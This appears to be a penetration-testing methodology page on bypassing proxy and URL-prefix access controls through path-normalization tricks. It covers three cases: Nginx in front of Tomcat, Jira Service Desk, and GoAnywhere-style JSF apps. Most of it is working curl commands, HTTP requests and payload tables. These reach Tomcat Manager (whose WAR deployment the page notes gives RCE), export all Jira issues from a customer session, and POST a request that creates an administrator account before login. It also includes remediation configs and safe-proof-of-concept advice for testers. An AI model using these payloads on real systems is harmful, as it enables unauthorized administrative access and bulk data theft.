# Proxy / ACL Path Normalization Bypass

## Overview

ACL restricting URL paths via prefix matching, blocklists, allowlists bypassable when security check + backend routing interpret URI differently. Embed traversal sequences (`..;/`, `../../`, `/a/../`) → ACL evaluates path not matching protected pattern, backend resolves to protected resource. Affects reverse proxies fronting Java servlets (Nginx→Tomcat), Java frameworks with URL-prefix ACLs (Jira Service Desk), managed-transfer platforms with exact-string URI blacklists (JSF apps).

## Indicators of Vulnerability

- 403 Forbidden (not 404) to sensitive path → endpoint exists, proxy/ACL blocking
- Java servlets (Tomcat, Jetty) behind reverse proxy (Nginx, Apache, HAProxy)
- URL-prefix ACL ("requests starting with `/servicedesk/customer/` allowed for session X")
- JSF apps with `SecurityFilter` exact-string URI comparisons
- Paths redirecting to login without traversal but succeed with traversal added
- `X-Powered-By: Servlet` or JSF headers leaking through proxy

---

## Variant 1: Nginx→Tomcat `..;/` Normalization Bypass

Nginx evaluates `location`/`deny` directives against raw URI. Tomcat normalizes `..;` (semicolon path param) as `..` before resolving servlet path → directory traversal. Nginx blocks `/manager/`/`/host-manager/` by prefix match; raw `/manager/..;/html` doesn't match block, Tomcat resolves to `/html`.

| Component | Interprets `/manager/..;/html` as |
|-----------|-----------------------------------|
| Nginx | `/manager/..;/html` — literal, not matched by `/manager/` block |
| Tomcat | `/manager/../html` → `/html` (web root) |

```
Browser → Nginx (reverse proxy, access control) → Apache Tomcat (backend)
```

### Exploitation

**Step 1 — Confirm Tomcat behind proxy**

```bash
curl -v https://target.example.com/manager/status
# Expected: 403 Forbidden — proxy blocking, endpoint exists
# Disqualifying: 404 Not Found
```

**Step 2 — Apply `..;/` payload**

```bash
curl -v "https://target.example.com/manager/..;/"
# Vulnerable: 200 OK
# Not vulnerable: 400/403
```

**Step 3 — Access mgmt endpoints**

```bash
curl -v "https://target.example.com/manager/..;/html"
curl -v "https://target.example.com/manager/..;/status"
curl -v "https://target.example.com/host-manager/..;/html"
```

**Step 4 — Enumerate from manager**

```bash
curl -s "https://target.example.com/manager/..;/status" | grep -i version
curl -v "https://target.example.com/examples/jsp/"
curl -v "https://target.example.com/examples/servlets/"
```

```bash
ffuf -u https://target.example.com/FUZZ -w tomcat-paths.txt
```

Wordlist (`tomcat-paths.txt`):
```
manager/html
manager/status
host-manager/html
examples/jsp/
examples/servlets/
```

### Example Requests

**Blocked:**
```http
GET /manager/html HTTP/1.1
Host: target.example.com

HTTP/1.1 403 Forbidden
```

**Bypassed:**
```http
GET /manager/..;/html HTTP/1.1
Host: target.example.com

HTTP/1.1 200 OK
Content-Type: text/html;charset=UTF-8
```

### Payload Variants

| Payload | Notes |
|---------|-------|
| `/manager/..;/` | Primary |
| `/manager;/..;/` | Semicolon in leading segment |
| `/servlet/..;/manager/html` | Alt entry via servlet path |
| `/manager/..;/host-manager/` | Access Host Manager via Manager prefix |

### Impact

Tomcat Manager access enables: WAR deployment (RCE), info disclosure (version, JVM), session mgmt, example app exploitation.

**Severity: P1** — WAR deployment = unauth RCE; info disclosure = P2.

### Remediation

```nginx
location ~* ^/(manager|host-manager) {
    return 403;
}
location ~* \.\. {
    return 403;
}
```

```xml
<Context antiResourceLocking="false" privileged="true">
    <Valve className="org.apache.catalina.valves.RemoteAddrValve"
           allow="127\.\d+\.\d+\.\d+|::1|0:0:0:0:0:0:0:1"/>
</Context>
```

---

## Variant 2: Tomcat Semicolon Path Parameter URL-Prefix Bypass (Jira Service Desk)

Jira Service Desk URL-prefix auth: requests starting `/servicedesk/` assumed customer portal scope. Jira on Tomcat → `..;` normalized as traversal. Low-priv customer account embeds `../../` → escape `/servicedesk/customer/` prefix → reach admin Jira at `/secure/`.

**Affected:** All <3.9.16; 3.10–3.16.7; 4.0–4.1.2; 4.2–4.2.4; 4.3–4.3.3; 4.4.0.
**Fixed:** 3.16.8, 4.1.3, 4.2.5, 4.3.4, 4.4.1.

### Exploitation

**Step 1 — Detect Service Desk**

```http
GET /servicedesk/ HTTP/1.1
Host: target.example.com
```

Redirect to login = running. "Sign up" link = self-registration → no creds needed.

**Step 2 — Register and authenticate**

Customer account → session cookie scoped to `/servicedesk/customer/`.

**Step 3 — Verify traversal (use Caido or `curl --path-as-is`)**

```http
GET /servicedesk/customer/../../secure/BrowseProjects.jspa HTTP/1.1
Host: target.example.com
Cookie: [customer portal session cookie]
```

Semicolon variant:
```http
GET /servicedesk/customer/..;/..;/secure/BrowseProjects.jspa HTTP/1.1
Host: target.example.com
Cookie: [customer portal session cookie]
```

**Step 4 — Export all Jira issues**

```http
GET /servicedesk/customer/../../sr/jira.issueviews:searchrequest-html-all-fields/temp/SearchRequest.html?jqlQuery=text+%7E+%22%22 HTTP/1.1
Host: target.example.com
Cookie: [customer portal session cookie]
```

XML fallback:
```http
GET /servicedesk/customer/../../sr/jira.issueviews:searchrequest-xml/temp/SearchRequest.xml?jqlQuery=text+%7E+%22%22 HTTP/1.1
Host: target.example.com
Cookie: [customer portal session cookie]
```

### Example Requests

**Normal:**
```http
GET /servicedesk/customer/portal/1 HTTP/1.1
Host: target.example.com
Cookie: JSESSIONID=<customer-session>

HTTP/1.1 200 OK
<!-- Customer portal content only -->
```

**Bypassed:**
```http
GET /servicedesk/customer/../../secure/BrowseProjects.jspa HTTP/1.1
Host: target.example.com
Cookie: JSESSIONID=<customer-session>

HTTP/1.1 200 OK
<!-- Full administrative Browse Projects page for ALL Jira projects -->
```

### Path Traversal Encoding Variants

| Variant | Encoding |
|---------|----------|
| `../../` | Plain (primary) |
| `..;/..;/` | Semicolon path-parameter (Tomcat-specific) |
| `%2e%2e%2f` | URL-encoded dots |
| `%2e%2e/` | URL-encoded dots, plain slash |
| `..%2f` | Plain dots, encoded slash |
| `%252e%252e%252f` | Double URL-encoded (WAF bypass) |

**Severity: P2** — unauth/low-priv read of all org Jira data.

---

## Variant 3: URI Exact-String Blacklist Bypass via `/a/../` Normalization (JSF / GoAnywhere-Style)

Apps using exact-string or `contains()` against static URI blacklist bypassable by inserting valid-but-irrelevant segment before traversal: `/a/../`. Filter evaluates `/a/../wizard/InitialAccountSetup.xhtml` → no blacklist match; container resolves to `/wizard/InitialAccountSetup.xhtml`.

GoAnywhere MFT's `SecurityFilter.doFilter()` used `URLAuthorizationCache#getAction` against `security-config.xml` via exact string.

```
SecurityFilter checks:  /a/../wizard/InitialAccountSetup.xhtml → no match → allowed
Servlet container resolves: /a/../wizard/InitialAccountSetup.xhtml → /wizard/InitialAccountSetup.xhtml → served
```

**JSF complication:** GET creates viewstate; POST references it. Pages crash HTTP 500 without session because `getUserPreferences()` returns null during init. **Workaround:** `Faces-Request: partial/ajax` → JSF partial rendering only, skips init.

### Exploitation

```bash
curl -v https://target.example.com/goanywhere/
curl -s https://target.example.com/goanywhere/admin/Login.xhtml | grep -i "javax.faces\|ViewState"
```

```http
GET /goanywhere/a/../wizard/InitialAccountSetup.xhtml HTTP/1.1
Host: target.example.com
Faces-Request: partial/ajax
```

Parse `javax.faces.ViewState` from partial-ajax body, then POST to create admin:

```http
POST /goanywhere/a/../wizard/InitialAccountSetup.xhtml HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

javax.faces.ViewState=<viewstate>&username=attacker&password=Attack3r!&...
```

**Additional paths:**

```http
GET /goanywhere/a/../admin/users/AddUser.xhtml HTTP/1.1
Host: target.example.com
Faces-Request: partial/ajax
```

```http
GET /goanywhere/webclient/a/../protected-resource HTTP/1.1
Host: target.example.com
```

### Example Requests

**Blocked:**
```http
GET /goanywhere/wizard/InitialAccountSetup.xhtml HTTP/1.1
Host: target.example.com

HTTP/1.1 302 Found
Location: /goanywhere/admin/Login.xhtml
```

**Bypassed:**
```http
GET /goanywhere/a/../wizard/InitialAccountSetup.xhtml HTTP/1.1
Host: target.example.com
Faces-Request: partial/ajax

HTTP/1.1 200 OK
Content-Type: text/xml
<!-- JSF partial response containing ViewState and rendered components -->
```

**Severity: P1** — pre-auth full admin creation.

---

## Validation and Impact Demonstration

```bash
curl -s -o baseline_blocked.html -w "%{http_code}" https://target.example.com/manager/html
curl -s -o bypass_attempt.html -w "%{http_code}" "https://target.example.com/manager/..;/html"
wc -c baseline_blocked.html bypass_attempt.html
```

Status change (403→200, 302→200) + meaningful content = exploitation confirmed.

**Safe POC approach:**
- Tomcat Manager: capture status page (read-only, no WAR deployment)
- Jira: retrieve Browse Projects (project names; no issue content)
- JSF/GoAnywhere: retrieve setup viewstate (don't create admin without authorization)

---

## Key Takeaways

1. **Access control belongs at resource layer, not URL.** Prefix matching, blocklists, allowlists fail when stack normalizes differently.
2. **Tomcat semicolon path-parameter = persistent bypass.** `;` text stripped before resolving → `..;` ≡ `..` to backend, different to upstream.
3. **Exact-string URI matching always bypassable.** Any check comparing raw URI to fixed string bypassable by traversal resolving to same path post-normalization.
4. **`Faces-Request: partial/ajax` = general JSF technique** for accessing pages without null pointer from missing session state.
5. **Browsers hide vulnerability during manual testing.** Use Caido or `curl --path-as-is`.
6. **403 ≠ 404.** 403 on sensitive mgmt path = resource exists, worth probing with traversal.
